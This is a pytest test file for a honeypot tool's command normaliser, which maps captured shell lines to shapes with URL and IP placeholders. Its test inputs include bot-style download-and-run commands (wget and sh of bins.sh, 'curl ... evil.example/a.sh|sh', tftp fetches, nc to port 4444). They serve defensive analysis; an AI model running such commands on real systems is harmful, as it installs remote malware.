import pytest

from honeylab.shapes import normalise


@pytest.mark.parametrize(
    ("line", "shape"),
    [
        ("cd /tmp; wget http://198.51.100.20/x86", "cd /tmp; wget <url>"),
        ("curl -s https://evil.example/a.sh|sh", "curl -s <url>|sh"),
        ("tftp -g -r x 203.0.113.9", "tftp -g -r x <ip>"),
        ("nc 203.0.113.9:4444", "nc <ip>"),
        ("ping 2001:db8::42", "ping <ip>"),
        ("echo   a    b", "echo a b"),
        ("uname -a", "uname -a"),
    ],
)
def test_urls_and_addresses(line, shape):
    assert normalise(line) == shape


def test_two_bots_same_script_same_shape():
    a = "cd /tmp; wget http://198.51.100.20/bins.sh; sh bins.sh"
    b = "cd /tmp;  wget http://203.0.113.77:8080/bins.sh; sh bins.sh"
    assert normalise(a) == normalise(b)


def test_times_and_versions_are_not_addresses():
    assert normalise("echo 10:30:15") == "echo 10:30:15"
    assert normalise("apt install a=1.2.3") == "apt install a=1.2.3"
